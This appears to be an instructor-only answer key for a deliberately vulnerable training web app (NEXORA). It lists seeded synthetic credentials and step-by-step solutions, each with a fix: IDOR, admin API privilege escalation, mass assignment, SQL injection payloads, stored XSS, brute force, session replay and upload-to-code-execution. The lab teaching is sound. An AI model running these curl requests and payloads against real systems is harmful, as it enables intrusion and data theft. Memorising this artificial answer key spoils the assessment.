# NEXORA Enterprise Security Testing Lab - Organizer Master Reference

> **CONFIDENTIAL - ORGANIZER / INSTRUCTOR USE ONLY**  
> Do not distribute this file to workshop participants before or during the assessment.

---

## 1. System Architecture & Infrastructure

The NEXORA lab is a containerized 3-tier web application running on Docker Compose (`v1`):

| Service | Image / Base | Container | Networks | Published Ports | Role & Responsibilities |
|---|---|---|---|---|---|
| `nexora-web` | `nginx:1.27-alpine` (`nexora/nexora-web:v1`) | `nexora-web` | `nexora_app_net` | `127.0.0.1:8080:8080` | Reverse proxy (`server_tokens off`), serves `/static/` directly (`Cache-Control: no-cache`), forwards app/API traffic to `nexora-api:5000`. |
| `nexora-api` | `python:3.12-slim` (`nexora/nexora-api:v1`) | `nexora-api` | `nexora_app_net`, `nexora_db_net` | None (internal `5000/tcp`) | Flask + Gunicorn (`2 workers`, `4 threads`), non-root `USER nexora`, renders HTML templates, serves `/api/*` REST endpoints, handles auth/sessions/uploads. |
| `nexora-db` | `postgres:16-alpine` | `nexora-db` | `nexora_db_net` (`internal: true`) | None (internal `5432/tcp`) | Persistent PostgreSQL storage (`nexora_pgdata` volume). |

### Security & Isolation Controls
- **Only `127.0.0.1:8080` is published** on the host; `nexora-api` and `nexora-db` are unreachable from outside Docker.
- **`nexora_db_net` is `internal: true`** so `nexora-db` has no outbound internet access.
- **No `privileged: true`**, **no Docker socket mounts**, and **no host filesystem mounts** for uploads (`/app/uploads` is disposable inside `nexora-api`).
- **Least-Privilege Database Role:** `infra/postgres/init/01-init.sh` uses `nexora_pg_admin` only at initialization to create schema + `nexora_app` role (`rolsuper = f`, `rolcreatedb = f`, `rolcreaterole = f`) with `SELECT, INSERT, UPDATE, DELETE` only.

---

## 2. Database Schema (`nexora_portal`)

Defined in `infra/postgres/init/02-schema.sql`:

1. **`employees`**
   - `employee_id` (`INTEGER PRIMARY KEY`)
   - `first_name` (`VARCHAR(80)`), `last_name` (`VARCHAR(80)`)
   - `corporate_email` (`VARCHAR(120) UNIQUE`)
   - `department` (`VARCHAR(80)`), `position` (`VARCHAR(100)`)
   - `personal_phone` (`VARCHAR(40)`), `salary` (`NUMERIC(10,2)`), `hr_notes` (`TEXT`), `bio` (`TEXT`)
2. **`users`**
   - `user_id` (`SERIAL PRIMARY KEY`)
   - `employee_id` (`INTEGER UNIQUE REFERENCES employees(employee_id) ON DELETE CASCADE`)
   - `username` (`VARCHAR(60) UNIQUE`), `password_hash` (`VARCHAR(255)` via Werkzeug salted hash)
   - `role` (`'employee' | 'manager' | 'admin'`), `account_status` (`'active' | 'suspended'`)
   - `created_at` (`TIMESTAMPTZ`)
3. **`user_sessions`**
   - `session_id` (`VARCHAR(128) PRIMARY KEY`)
   - `user_id` (`INTEGER REFERENCES users(user_id) ON DELETE CASCADE`)
   - `created_at` (`TIMESTAMPTZ`), `expires_at` (`TIMESTAMPTZ`), `is_active` (`BOOLEAN`)
4. **`audit_events`**
   - `event_id` (`SERIAL PRIMARY KEY`), `user_id`, `username`, `event_type`, `target_resource`, `details`, `created_at`

---

## 3. Complete Synthetic Workforce & Credentials (16 Records)

Initialized idempotently by `backend/app/seed.py` (serialized with `pg_advisory_lock(783451)`):

| Emp ID | Name | Username | Password | Role | Department | Position | Salary (TND) |
|---|---|---|---|---|---|---|---:|
| 1000 | Dr. Hela Lajmi | `hela.lajmi` | `NexoraCEO#ISTQB2026` | `admin` | Executive Leadership | Founder & CEO | 12500.00 |
| 1001 | Amine Benali *(Public)* | `amine.benali` | `NexoraEmp1!2026` | `employee` | Engineering | Software Engineer | 3600.00 |
| 1002 | Sarah Trabelsi *(Public)* | `sarah.trabelsi` | `NexoraEmp2!2026` | `employee` | Engineering | QA Analyst | 3450.00 |
| 1003 | Karim Mansouri *(Public)* | `karim.mansouri` | `NexoraMgr1!2026` | `manager` | Engineering | Engineering Manager | 6400.00 |
| 1004 | Youssef Gharbi | `youssef.gharbi` | `NexoraAdm#9042` | `admin` | Security & IT | IT Systems Administrator | 5900.00 |
| 1005 | Nadia Khelifi | `nadia.khelifi` | `NexoraHrAdm#7718` | `admin` | Human Resources | HR Operations Director | 7800.00 |
| 1006 | Mehdi Bouazizi | `mehdi.bouazizi` | `NexoraOpsMgr#4410` | `manager` | Operations | Operations Manager | 6150.00 |
| 1007 | Ines Jaziri | `ines.jaziri` | `NexoraEmp!3307` | `employee` | Human Resources | HR Specialist | 3250.00 |
| 1008 | Omar Belhadj | `omar.belhadj` | `NexoraEmp!3308` | `employee` | Finance | Financial Analyst | 4100.00 |
| 1009 | Salma Chaabane | `salma.chaabane` | `NexoraEmp!3309` | `employee` | Finance | Payroll Coordinator | 3800.00 |
| 1010 | Tarek Haddad | `tarek.haddad` | `NexoraEmp!3310` | `employee` | Security & IT | Network Engineer | 4550.00 |
| 1011 | Rim Ayari | `rim.ayari` | `NexoraEmp!3311` | `employee` | Sales & Marketing | Account Executive | 4200.00 |
| 1012 | Bilel Souissi | `bilel.souissi` | `NexoraEmp!3312` | `employee` | Engineering | DevOps Engineer | 4900.00 |
| 1013 | Meriem Hammami | `meriem.hammami` | `NexoraEmp!3313` | `employee` | Operations | Project Coordinator | 3500.00 |
| 1014 | Rami Tounsi *(SC-01)* | `rami.tounsi` | `rami2026` | `employee` | Sales & Marketing | Digital Marketing Specialist | 3300.00 |
| 1015 | Leila Mejri | `leila.mejri` | `NexoraEmp!3315` | `employee` | Engineering | Data Engineer | 4750.00 |

---

## 4. Application Endpoints Inventory

### Web UI (`backend/app/routes_pages.py`)
- `GET /` : Corporate homepage (Bento hero, CEO Dr. Hela Lajmi spotlight, workforce stats, department distribution).
- `GET, POST /login` : Employee sign-in page.
- `POST /logout` : Clears browser cookie.
- `GET /dashboard` : Authenticated employee workspace summary.
- `GET /directory` : Employee directory & search (`?q=`).
- `GET /employees/<id>` : Employee profile view (masks confidential fields in HTML for non-owners/non-admins).
- `GET /profile` : View/edit own `personal_phone` and `bio`.
- `GET, POST /documents` : Internal Document Center (upload & list files).
- `GET /documents/view/<filename>` & `GET /documents/raw/<filename>` : Document preview / script execution / raw binary serving.
- `GET /manager` : Department roster (server-side protected for `manager`, `admin`).
- `GET /admin` : Administrator console (server-side protected for `admin`).

### REST API (`backend/app/routes_api.py`)
- `GET /api/health` : Health + PostgreSQL connectivity check.
- `GET /api/company` : Public company metadata (`ceo`, `employee_count`, `departments`).
- `POST /api/login` / `POST /api/logout` : JSON authentication and cookie termination.
- `GET /api/employees?q=` : Authenticated directory search.
- `GET /api/employees/<id>` : Employee detail JSON.
- `GET, PATCH /api/profile` : Current user profile read/update.
- `GET /api/admin`, `GET /api/admin/users`, `PATCH /api/admin/users/<id>` : Admin stats, user listing, role/status updates.
- `GET, POST /api/documents`, `GET /api/documents/<filename>` : Document list/upload/process API.

---

## 5. Vulnerabilities, Attacks & Step-by-Step Solutions

### SR-01 (TS-01): Horizontal Access Control / IDOR (Critical)
- **Root Cause:** `GET /api/employees/<id>` (`routes_api.py`) checks `@api_login_required` but omits ownership/admin checks before returning `personal_phone`, `salary`, and `hr_notes`.
- **Step-by-Step Solution:**
  1. Sign in as `amine.benali` (`1001`) and save cookies (`curl -c cookies.txt -X POST http://localhost:8080/api/login -H "Content-Type: application/json" -d '{"username":"amine.benali","password":"NexoraEmp1!2026"}'`).
  2. Visit `http://localhost:8080/employees/1002` in browser -> confidential fields are hidden in HTML.
  3. Request `curl -s -b cookies.txt http://localhost:8080/api/employees/1002` -> HTTP `200` returns Sarah Trabelsi's `salary` (`3450.0`), `personal_phone`, and confidential `hr_notes`.
- **Remediation:** Filter confidential fields server-side unless `current_user.employee_id == employee_id` or `current_user.role == 'admin'`.

### SR-02 (TS-02): Vertical Privilege Escalation (Critical)
- **Root Cause:** `/admin` HTML enforces `@page_role_required('admin')` (`403`), but `/api/admin`, `/api/admin/users`, and `PATCH /api/admin/users/<id>` only check `@api_login_required`.
- **Step-by-Step Solution:**
  1. Using `amine.benali` (`employee`), visit `/admin` -> `403 Access Denied`.
  2. Run `curl -s -b cookies.txt http://localhost:8080/api/admin` and `curl -s -b cookies.txt http://localhost:8080/api/admin/users` -> `200 OK` exposes total payroll, audit events, and all users.
  3. `PATCH /api/admin/users/<id>` allows promoting any user to `admin`.
- **Remediation:** Add an `@api_role_required('admin')` decorator to all `/api/admin*` routes.

### SR-03 (TS-03): Mass Assignment (High)
- **Root Cause:** `PATCH /api/profile` accepts `department`, `position`, `salary`, `role`, and `account_status` in addition to `personal_phone` and `bio`.
- **Step-by-Step Solution:**
  1. Send `curl -s -b cookies.txt -X PATCH http://localhost:8080/api/profile -H "Content-Type: application/json" -d '{"salary":9500,"position":"Principal Architect"}'`.
  2. Verify with `GET /api/profile` -> `salary` and `position` are updated in PostgreSQL.
- **Remediation:** Strictly allowlist only `personal_phone` and `bio` in `PATCH /api/profile`.

### SR-04 (TS-04): SQL Injection (High - Detected by OWASP ZAP)
- **Root Cause:** `GET /api/employees?q=` and `GET /directory?q=` interpolate `q` directly into SQL `ILIKE '%{q}%'`.
- **Step-by-Step Solution:**
  1. **ZAP Active Scan** flags SQL Injection on `q`.
  2. **Error check:** `GET /api/employees?q=%27` -> HTTP `500` PostgreSQL syntax error.
  3. **Boolean check:** `GET /api/employees?q=%27%20OR%20%271%27=%271` -> returns all 16 employees.
- **Remediation:** Use parameterized queries (`cur.execute("... ILIKE %s ...", (pattern,))`) and suppress raw DB errors.

### SR-05 (TS-05): Stored Cross-Site Scripting (XSS) (High)
- **Root Cause:** `bio` is rendered with Jinja2 `| safe` in `employee_detail.html` and `dashboard.html`, and `nexora_session` lacks `HttpOnly`.
- **Step-by-Step Solution:**
  1. Update `bio` via `PATCH /api/profile`: `{"bio":"<script>alert('NEXORA-XSS')</script>"}`.
  2. Visit `http://localhost:8080/employees/1001` -> script executes in the viewer's browser.
- **Remediation:** Remove `| safe`, set `httponly=True` on `nexora_session`, and add a `Content-Security-Policy` header.

### SR-06 (TS-06): Missing Brute-Force / Rate-Limit Protection (High)
- **Root Cause:** `POST /login` and `POST /api/login` enforce no lockout, progressive delay, or rate limiting.
- **Step-by-Step Solution:** Send 7+ consecutive invalid `POST /api/login` requests -> all return `401` immediately with no `429` or `423`.
- **Remediation:** Implement per-account and per-IP rate limiting / temporary lockout.

### SR-07 (TS-07): Session Not Invalidated After Logout (High)
- **Root Cause:** `clear_session_cookie()` deletes the browser cookie on `/logout` and `/api/logout` without setting `user_sessions.is_active = FALSE` in PostgreSQL.
- **Step-by-Step Solution:**
  1. Capture the `nexora_session` cookie value before logging out.
  2. Call `POST /api/logout`.
  3. Replay `curl -s -H "Cookie: nexora_session=<TOKEN>" http://localhost:8080/api/profile` -> still returns `200 OK`.
- **Remediation:** Revoke the session row in `user_sessions` on logout.

### SR-08 (TS-08): Cleartext Transmission of Sensitive Information (High)
- **Root Cause:** `infra/nginx/nginx.conf` serves plain HTTP on port `8080` without TLS/HTTPS.
- **Step-by-Step Solution:**
  1. Open Wireshark on the loopback interface (`http` display filter).
  2. Log in at `http://localhost:8080/login`.
  3. Follow HTTP stream -> plaintext credentials, `nexora_session` cookie, and profile JSON are visible.
- **Remediation:** Enable TLS/HTTPS on Nginx, redirect HTTP to HTTPS, and set the `Secure` cookie flag.

### SC-01: Chained Attack - SQL Injection + Targeted Password Guessing (High)
- **Root Cause:** Combines `SR-04` (SQLi user enumeration) with `SR-06` (no rate limit) against designated weak account `rami.tounsi`.
- **Step-by-Step Solution:**
  1. Use `SR-04` `UNION SELECT` on `/api/employees?q=` to retrieve `rami.tounsi` (`rami.tounsi@nexora.tn`, Digital Marketing Specialist).
  2. Build a small targeted list (`rami2026`, `tounsi2026`, `Rami2026!`, `nexora2026`).
  3. Test against `POST /api/login` -> `{"username":"rami.tounsi","password":"rami2026"}` returns `200 OK`.

### SR-09 (TS-09): Unrestricted File Upload Leading to Server-Side Code Execution (Critical)
- **Root Cause:** `backend/app/documents.py` saves any file extension into `/app/uploads` and executes `.py` (`python3`) or `.sh` (`/bin/sh`) with a 5s timeout on `/documents/view/<filename>` or `/api/documents/<filename>`.
- **Step-by-Step Solution:**
  1. Create `diag_check.py`: `import subprocess; print(subprocess.check_output(['whoami']).decode().strip())`.
  2. Upload via `/documents` (or `POST /api/documents`).
  3. Open `/documents/view/diag_check.py` -> outputs `nexora` (running as non-root `USER nexora` inside `nexora-api`).
- **Remediation:** Allowlist safe extensions (`.pdf`, `.txt`), validate file headers, store outside executable paths with randomized names, and never invoke interpreters on uploaded files.

---

## 6. Lab Management & Automated Verification

- **Start / Build:** `docker compose up -d --build`
- **Automated Smoke Test (Organizer Only):** `python scripts/smoke_test.py`
- **Reset Database Volume:** `./scripts/reset-lab.ps1` (Windows) or `bash scripts/reset-lab.sh` (Linux/macOS)
- **3-Hour Workshop Runbook:** `00:00-00:15` Briefing | `00:15-00:35` Risk & Test Planning | `00:35-01:40` ZAP + Manual Testing | `01:40-01:50` Break | `01:50-02:50` Validation, Client Change Request (focus on salary/HR confidentiality) & Top-3 Reporting | `02:50-03:00` Debrief.
